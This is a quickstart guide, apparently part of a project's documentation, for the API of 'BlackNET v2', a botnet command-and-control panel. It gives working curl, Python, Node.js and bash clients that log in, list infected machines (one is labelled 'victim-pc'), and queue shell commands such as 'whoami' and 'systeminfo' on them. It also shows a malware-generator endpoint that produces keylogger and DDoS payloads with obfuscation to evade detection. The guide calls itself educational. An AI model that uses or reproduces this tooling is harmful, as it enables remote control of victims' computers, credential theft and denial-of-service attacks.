# BlackNET v2 API Quickstart Guide

## 🚀 Get Started in 5 Minutes

This guide will help you get up and running with the BlackNET v2 API in just a few minutes. We'll cover authentication, basic operations, and provide ready-to-use code examples.

## 📋 Prerequisites

- **BlackNET v2 instance** running (see [Installation Guide](installation.md))
- **API credentials** (username/password or API key)
- **Basic programming knowledge** (any language)
- **HTTP client** (curl, Postman, or your favorite tool)

## 🔐 Step 1: Authentication

### 1.1 Get Your API Token

**Using curl:**
```bash
curl -X POST http://localhost:3000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{
    "username": "your_username",
    "email": "your.email@example.com",
    "password": "your_password"
  }'
```

**Response:**
```json
{
  "success": true,
  "token": "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9...",
  "refreshToken": "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9...",
  "expiresIn": 3600,
  "user": {
    "id": "uuid",
    "username": "your_username",
    "role": "user",
    "permissions": ["read", "write"]
  }
}
```

**Save your token** - you'll need it for all subsequent requests:
```bash
TOKEN="eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9..."
```

### 1.2 Using Your Token

**Include the token in all API requests:**
```bash
curl -H "Authorization: Bearer $TOKEN" \
     http://localhost:3000/api/clients
```

## 📊 Step 2: Basic Operations

### 2.1 Check System Health

**Quick health check:**
```bash
curl http://localhost:3000/api/health
```

**Response:**
```json
{
  "success": true,
  "timestamp": "2024-01-15T10:30:00Z",
  "version": "2.1.0",
  "services": {
    "database": "up",
    "redis": "up",
    "api": "up"
  }
}
```

### 2.2 List Connected Clients

**Get all clients:**
```bash
curl -H "Authorization: Bearer $TOKEN" \
     http://localhost:3000/api/clients
```

**Response:**
```json
{
  "success": true,
  "data": {
    "clients": [
      {
        "id": "client-uuid-1",
        "clientId": "bot-001",
        "ipAddress": "192.168.1.100",
        "hostname": "victim-pc",
        "operatingSystem": "Windows 10",
        "status": "online",
        "lastSeen": "2024-01-15T10:30:00Z",
        "createdAt": "2024-01-15T09:00:00Z"
      }
    ],
    "pagination": {
      "page": 1,
      "limit": 50,
      "total": 1,
      "pages": 1
    }
  }
}
```

### 2.3 Send a Command

**Send a simple command:**
```bash
curl -X POST http://localhost:3000/api/commands \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "clientIds": ["client-uuid-1"],
    "command": {
      "type": "shell",
      "parameters": {
        "command": "echo Hello from BlackNET!"
      }
    }
  }'
```

**Response:**
```json
{
  "success": true,
  "data": {
    "commandId": "command-uuid",
    "status": "queued",
    "message": "Command queued for execution"
  }
}
```

### 2.4 Check Command Status

**Get command status:**
```bash
curl -H "Authorization: Bearer $TOKEN" \
     http://localhost:3000/api/commands/command-uuid
```

**Response:**
```json
{
  "success": true,
  "data": {
    "command": {
      "id": "command-uuid",
      "type": "shell",
      "status": "completed",
      "result": "Hello from BlackNET!",
      "executedAt": "2024-01-15T10:31:00Z",
      "createdAt": "2024-01-15T10:30:00Z"
    }
  }
}
```

## 💻 Step 3: Code Examples

### 3.1 Python Example

**Complete Python client:**
```python
import requests
import json
from typing import Dict, List, Optional

class BlackNETClient:
    def __init__(self, base_url: str = "http://localhost:3000"):
        self.base_url = base_url
        self.token = None
        self.session = requests.Session()

    def login(self, username: str, password: str) -> bool:
        """Authenticate with the API"""
        url = f"{self.base_url}/api/auth/login"
        data = {
            "username": username,
            "password": password
        }

        response = self.session.post(url, json=data)

        if response.status_code == 200:
            result = response.json()
            if result.get("success"):
                self.token = result["token"]
                self.session.headers.update({
                    "Authorization": f"Bearer {self.token}"
                })
                return True
        return False

    def get_clients(self) -> List[Dict]:
        """Get all connected clients"""
        url = f"{self.base_url}/api/clients"
        response = self.session.get(url)

        if response.status_code == 200:
            result = response.json()
            if result.get("success"):
                return result["data"]["clients"]
        return []

    def send_command(self, client_ids: List[str], command_type: str, parameters: Dict) -> Optional[str]:
        """Send a command to clients"""
        url = f"{self.base_url}/api/commands"
        data = {
            "clientIds": client_ids,
            "command": {
                "type": command_type,
                "parameters": parameters
            }
        }

        response = self.session.post(url, json=data)

        if response.status_code == 200:
            result = response.json()
            if result.get("success"):
                return result["data"]["commandId"]
        return None

    def get_command_status(self, command_id: str) -> Optional[Dict]:
        """Get command execution status"""
        url = f"{self.base_url}/api/commands/{command_id}"
        response = self.session.get(url)

        if response.status_code == 200:
            result = response.json()
            if result.get("success"):
                return result["data"]["command"]
        return None

# Usage example
if __name__ == "__main__":
    client = BlackNETClient()

    # Login
    if client.login("your_username", "your_password"):
        print("✅ Login successful")

        # Get clients
        clients = client.get_clients()
        print(f"📋 Found {len(clients)} clients")

        if clients:
            # Send a command
            client_ids = [clients[0]["id"]]
            command_id = client.send_command(
                client_ids,
                "shell",
                {"command": "whoami && pwd"}
            )

            if command_id:
                print(f"📤 Command sent: {command_id}")

                # Check status
                import time
                time.sleep(2)  # Wait a bit
                status = client.get_command_status(command_id)
                if status:
                    print(f"📊 Status: {status['status']}")
                    if status.get("result"):
                        print(f"📝 Result: {status['result']}")
    else:
        print("❌ Login failed")
```

### 3.2 JavaScript/Node.js Example

**Node.js client:**
```javascript
const axios = require('axios');

class BlackNETAPI {
    constructor(baseURL = 'http://localhost:3000') {
        this.baseURL = baseURL;
        this.token = null;
        this.client = axios.create({
            baseURL: this.baseURL,
            timeout: 10000
        });
    }

    async login(username, password) {
        try {
            const response = await this.client.post('/api/auth/login', {
                username,
                password
            });

            if (response.data.success) {
                this.token = response.data.token;
                this.client.defaults.headers.common['Authorization'] = `Bearer ${this.token}`;
                return true;
            }
        } catch (error) {
            console.error('Login failed:', error.message);
        }
        return false;
    }

    async getClients() {
        try {
            const response = await this.client.get('/api/clients');
            if (response.data.success) {
                return response.data.data.clients;
            }
        } catch (error) {
            console.error('Failed to get clients:', error.message);
        }
        return [];
    }

    async sendCommand(clientIds, commandType, parameters) {
        try {
            const response = await this.client.post('/api/commands', {
                clientIds,
                command: {
                    type: commandType,
                    parameters
                }
            });

            if (response.data.success) {
                return response.data.data.commandId;
            }
        } catch (error) {
            console.error('Failed to send command:', error.message);
        }
        return null;
    }

    async getCommandStatus(commandId) {
        try {
            const response = await this.client.get(`/api/commands/${commandId}`);
            if (response.data.success) {
                return response.data.data.command;
            }
        } catch (error) {
            console.error('Failed to get command status:', error.message);
        }
        return null;
    }
}

// Usage example
async function main() {
    const api = new BlackNETAPI();

    // Login
    const loggedIn = await api.login('your_username', 'your_password');
    if (!loggedIn) {
        console.log('❌ Login failed');
        return;
    }
    console.log('✅ Login successful');

    // Get clients
    const clients = await api.getClients();
    console.log(`📋 Found ${clients.length} clients`);

    if (clients.length > 0) {
        // Send command
        const commandId = await api.sendCommand(
            [clients[0].id],
            'shell',
            { command: 'echo "Hello from Node.js!"' }
        );

        if (commandId) {
            console.log(`📤 Command sent: ${commandId}`);

            // Wait and check status
            setTimeout(async () => {
                const status = await api.getCommandStatus(commandId);
                if (status) {
                    console.log(`📊 Status: ${status.status}`);
                    if (status.result) {
                        console.log(`📝 Result: ${status.result}`);
                    }
                }
            }, 3000);
        }
    }
}

main().catch(console.error);
```

### 3.3 Bash Script Example

**Simple bash automation:**
```bash
#!/bin/bash

# BlackNET v2 API Quickstart Script
BASE_URL="http://localhost:3000"
USERNAME="your_username"
PASSWORD="your_password"

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m' # No Color

# Function to print colored output
print_status() {
    echo -e "${GREEN}[INFO]${NC} $1"
}

print_error() {
    echo -e "${RED}[ERROR]${NC} $1"
}

print_warning() {
    echo -e "${YELLOW}[WARNING]${NC} $1"
}

# Login and get token
print_status "Logging in..."
LOGIN_RESPONSE=$(curl -s -X POST "$BASE_URL/api/auth/login" \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"$USERNAME\",\"password\":\"$PASSWORD\"}")

if echo "$LOGIN_RESPONSE" | grep -q '"success":true'; then
    TOKEN=$(echo "$LOGIN_RESPONSE" | grep -o '"token":"[^"]*' | cut -d'"' -f4)
    print_status "Login successful"
else
    print_error "Login failed"
    echo "$LOGIN_RESPONSE"
    exit 1
fi

# Get clients
print_status "Getting clients..."
CLIENTS_RESPONSE=$(curl -s -H "Authorization: Bearer $TOKEN" \
    "$BASE_URL/api/clients")

if echo "$CLIENTS_RESPONSE" | grep -q '"success":true'; then
    CLIENT_COUNT=$(echo "$CLIENTS_RESPONSE" | grep -o '"total":[0-9]*' | cut -d':' -f2)
    print_status "Found $CLIENT_COUNT clients"

    # Extract first client ID
    CLIENT_ID=$(echo "$CLIENTS_RESPONSE" | grep -o '"id":"[^"]*' | head -1 | cut -d'"' -f4)

    if [ -n "$CLIENT_ID" ]; then
        print_status "Using client: $CLIENT_ID"

        # Send a test command
        print_status "Sending test command..."
        COMMAND_RESPONSE=$(curl -s -X POST "$BASE_URL/api/commands" \
            -H "Authorization: Bearer $TOKEN" \
            -H "Content-Type: application/json" \
            -d "{\"clientIds\":[\"$CLIENT_ID\"],\"command\":{\"type\":\"shell\",\"parameters\":{\"command\":\"echo Hello from BlackNET API!\"}}}")

        if echo "$COMMAND_RESPONSE" | grep -q '"success":true'; then
            COMMAND_ID=$(echo "$COMMAND_RESPONSE" | grep -o '"commandId":"[^"]*' | cut -d'"' -f4)
            print_status "Command sent successfully: $COMMAND_ID"

            # Wait a moment then check status
            sleep 2
            STATUS_RESPONSE=$(curl -s -H "Authorization: Bearer $TOKEN" \
                "$BASE_URL/api/commands/$COMMAND_ID")

            if echo "$STATUS_RESPONSE" | grep -q '"status":"completed"'; then
                RESULT=$(echo "$STATUS_RESPONSE" | grep -o '"result":"[^"]*' | cut -d'"' -f4)
                print_status "Command completed with result: $RESULT"
            else
                print_warning "Command not completed yet"
            fi
        else
            print_error "Failed to send command"
            echo "$COMMAND_RESPONSE"
        fi
    else
        print_warning "No clients available"
    fi
else
    print_error "Failed to get clients"
    echo "$CLIENTS_RESPONSE"
fi

print_status "API quickstart completed!"
```

## 🔧 Step 4: Advanced Operations

### 4.1 Working with Multiple Clients

**Send command to multiple clients:**
```bash
curl -X POST http://localhost:3000/api/commands \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "clientIds": ["client-uuid-1", "client-uuid-2", "client-uuid-3"],
    "command": {
      "type": "shell",
      "parameters": {
        "command": "systeminfo"
      }
    }
  }'
```

### 4.2 Filtering and Pagination

**Get clients with filters:**
```bash
curl -H "Authorization: Bearer $TOKEN" \
     "http://localhost:3000/api/clients?page=1&limit=10&status=online&country=US"
```

**Available filters:**
- `page`: Page number (default: 1)
- `limit`: Items per page (default: 50, max: 1000)
- `status`: Client status (online/offline)
- `country`: Country code (US, DE, etc.)
- `os`: Operating system

### 4.3 Malware Generation

**Generate educational malware:**
```bash
curl -X POST http://localhost:3000/api/generator/malware \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "type": "python",
    "platform": "linux",
    "configuration": {
      "serverUrl": "http://localhost:3000",
      "clientId": "educational-bot-001",
      "features": ["ddos", "keylogger"],
      "antiDetection": {
        "obfuscation": true,
        "encryption": true
      }
    }
  }'
```

### 4.4 Analytics and Monitoring

**Get dashboard statistics:**
```bash
curl -H "Authorization: Bearer $TOKEN" \
     http://localhost:3000/api/analytics/dashboard
```

**Get geographic distribution:**
```bash
curl -H "Authorization: Bearer $TOKEN" \
     http://localhost:3000/api/analytics/geography
```

## 📱 Step 5: Postman Collection

**Import this Postman collection for easy testing:**

```json
{
  "info": {
    "name": "BlackNET v2 API",
    "description": "Complete API collection for BlackNET v2",
    "schema": "https://schema.getpostman.com/json/collection/v2.1.0/collection.json"
  },
  "item": [
    {
      "name": "Authentication",
      "item": [
        {
          "name": "Login",
          "request": {
            "method": "POST",
            "header": [
              {
                "key": "Content-Type",
                "value": "application/json"
              }
            ],
            "body": {
              "mode": "raw",
              "raw": "{\n  \"username\": \"your_username\",\n  \"password\": \"your_password\"\n}"
            },
            "url": {
              "raw": "{{base_url}}/api/auth/login",
              "host": ["{{base_url}}"],
              "path": ["api", "auth", "login"]
            }
          }
        }
      ]
    },
    {
      "name": "Clients",
      "item": [
        {
          "name": "Get All Clients",
          "request": {
            "method": "GET",
            "header": [
              {
                "key": "Authorization",
                "value": "Bearer {{token}}"
              }
            ],
            "url": {
              "raw": "{{base_url}}/api/clients",
              "host": ["{{base_url}}"],
              "path": ["api", "clients"]
            }
          }
        }
      ]
    },
    {
      "name": "Commands",
      "item": [
        {
          "name": "Send Command",
          "request": {
            "method": "POST",
            "header": [
              {
                "key": "Authorization",
                "value": "Bearer {{token}}"
              },
              {
                "key": "Content-Type",
                "value": "application/json"
              }
            ],
            "body": {
              "mode": "raw",
              "raw": "{\n  \"clientIds\": [\"client-uuid\"],\n  \"command\": {\n    \"type\": \"shell\",\n    \"parameters\": {\n      \"command\": \"echo Hello World\"\n    }\n  }\n}"
            },
            "url": {
              "raw": "{{base_url}}/api/commands",
              "host": ["{{base_url}}"],
              "path": ["api", "commands"]
            }
          }
        }
      ]
    }
  ],
  "variable": [
    {
      "key": "base_url",
      "value": "http://localhost:3000"
    },
    {
      "key": "token",
      "value": ""
    }
  ]
}
```

## 🎯 Step 6: Best Practices

### 6.1 Error Handling

**Always check for errors:**
```python
response = requests.get(f"{base_url}/api/clients", headers=headers)

if response.status_code == 200:
    data = response.json()
    if data.get("success"):
        clients = data["data"]["clients"]
    else:
        print(f"API Error: {data.get('error', {}).get('message')}")
else:
    print(f"HTTP Error: {response.status_code}")
```

### 6.2 Rate Limiting

**Respect API rate limits:**
```python
import time
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

# Configure retry strategy
retry_strategy = Retry(
    total=3,
    status_forcelist=[429, 500, 502, 503, 504],
    method_whitelist=["HEAD", "GET", "OPTIONS"],
    backoff_factor=1
)

adapter = HTTPAdapter(max_retries=retry_strategy)
http = requests.Session()
http.mount("http://", adapter)
http.mount("https://", adapter)
```

### 6.3 Token Management

**Handle token expiration:**
```python
def refresh_token_if_needed(func):
    def wrapper(self, *args, **kwargs):
        # Check if token is expired
        if self.is_token_expired():
            self.refresh_token()
        return func(self, *args, **kwargs)
    return wrapper

class BlackNETClient:
    def is_token_expired(self):
        # Decode JWT and check expiration
        try:
            payload = jwt.decode(self.token, options={"verify_signature": False})
            return payload['exp'] < time.time()
        except:
            return True

    def refresh_token(self):
        # Implement token refresh logic
        pass
```

## 🚨 Common Issues and Solutions

### Authentication Issues

**"Invalid token" error:**
```bash
# Check if token is valid
curl -H "Authorization: Bearer $TOKEN" http://localhost:3000/api/health

# If invalid, login again
curl -X POST http://localhost:3000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"your_username","password":"your_password"}'
```

**Token expired:**
```bash
# Use refresh token
curl -X POST http://localhost:3000/api/auth/refresh \
  -H "Content-Type: application/json" \
  -d '{"refreshToken":"your_refresh_token"}'
```

### Permission Issues

**"Insufficient permissions" error:**
```json
{
  "success": false,
  "error": {
    "code": "AUTHORIZATION_FAILED",
    "message": "Insufficient permissions for this operation"
  }
}
```

**Solutions:**
1. Check your user role
2. Request additional permissions from admin
3. Verify you're using the correct endpoint

### Network Issues

**Connection timeout:**
```bash
# Increase timeout
curl --connect-timeout 10 --max-time 30 \
     http://localhost:3000/api/clients
```

**DNS resolution issues:**
```bash
# Use IP address instead of hostname
curl http://127.0.0.1:3000/api/health

# Check DNS resolution
nslookup localhost
```

## 📚 Next Steps

### Explore More Features

1. **Web Dashboard**: Visit `http://localhost:3000` for the full web interface
2. **Advanced Commands**: Try DDoS simulation and file operations
3. **Malware Generator**: Create educational malware samples
4. **Analytics**: Explore geographic and performance data
5. **Real-time Updates**: Use WebSocket for live client updates

### Learn More

- **Complete API Documentation**: [api.md](api.md)
- **User Guide**: [user-guide.md](user-guide.md)
- **Educational Materials**: [educational-materials.md](educational-materials.md)
- **Troubleshooting**: [troubleshooting.md](troubleshooting.md)

### Join the Community

- **GitHub**: [github.com/your-org/blacknet-v2](https://github.com/your-org/blacknet-v2)
- **Forum**: [community.blacknet-v2.org](https://community.blacknet-v2.org)
- **Discord**: [discord.gg/blacknet-v2](https://discord.gg/blacknet-v2)

---

**🎉 Congratulations!** You're now ready to use the BlackNET v2 API. Remember to always use this platform responsibly and ethically for educational purposes only.

**Need help?** Check the [Troubleshooting Guide](troubleshooting.md) or visit our [Community Forum](https://community.blacknet-v2.org).